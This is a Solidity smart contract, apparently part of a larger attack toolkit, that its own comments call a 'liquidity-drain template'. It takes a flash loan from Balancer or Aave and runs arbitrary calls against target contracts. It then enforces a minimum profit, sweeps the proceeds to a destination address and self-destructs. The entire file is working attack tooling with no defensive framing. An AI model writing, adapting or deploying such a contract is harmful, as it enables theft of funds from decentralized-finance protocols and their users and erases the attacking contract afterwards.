// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {AttackBase} from "../AttackBase.sol";

/// @notice Liquidity-drain template: takes a flash loan from Balancer or Aave
/// and executes an arbitrary sequence of calls against the target, then repays
/// and sweeps the profit token.
/// Params: abi.encode(address provider, address borrowToken, uint256 borrowAmount,
///                     address[ ] targets, bytes[ ] calls, address profitToken, uint256 minProfit)
contract LiquidityAttack is AttackBase {
    address private _profitToken;
    uint256 private _minProfit;
    address private _borrowToken;
    uint256 private _borrowAmount;
    uint256 private _repayOwed;

    constructor(address payable owner_, address payable destination_)
        AttackBase(owner_, destination_)
    {}

    function run(bytes calldata params) external payable onlyOwner {
        (
            address provider,
            address borrowToken,
            uint256 borrowAmount,
            address[] memory targets,
            bytes[] memory calls,
            address profitToken,
            uint256 minProfit
        ) = abi.decode(params, (address, address, uint256, address[], bytes[], address, uint256));

        _profitToken = profitToken;
        _minProfit = minProfit;
        _borrowToken = borrowToken;
        _borrowAmount = borrowAmount;

        uint256 before = _balance(profitToken);
        if (borrowAmount > 0 && provider != address(0)) {
            address[] memory tokens = new address[](1);
            uint256[] memory amounts = new uint256[](1);
            tokens[0] = borrowToken;
            amounts[0] = borrowAmount;
            _loanKindSet(1, provider);
            _call(
                provider,
                abi.encodeWithSignature(
                    "flashLoan(address,address[],uint256[],bytes)",
                    address(this), tokens, amounts, abi.encode(targets, calls)
                )
            );
        } else {
            for (uint256 i = 0; i < targets.length; i++) {
                _call(targets[i], calls[i]);
            }
        }
        uint256 profit = _balance(profitToken) - before;
        _enforceProfit(profit, _minProfit);
        _sweep(profitToken);
        _destroy();
    }

    function _onFlashLoan(
        uint8,
        address[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory fees,
        bytes memory userData
    ) internal override {
        (address[] memory targets, bytes[] memory calls) = abi.decode(userData, (address[], bytes[]));
        for (uint256 i = 0; i < targets.length; i++) {
            _call(targets[i], calls[i]);
        }
        // repay Balancer: approve vault for amount + fee
        if (tokens.length > 0) {
            uint256 owed = amounts[0] + fees[0];
            _repayOwed = owed;
            _approve(tokens[0], msg.sender, owed);
        }
    }
}
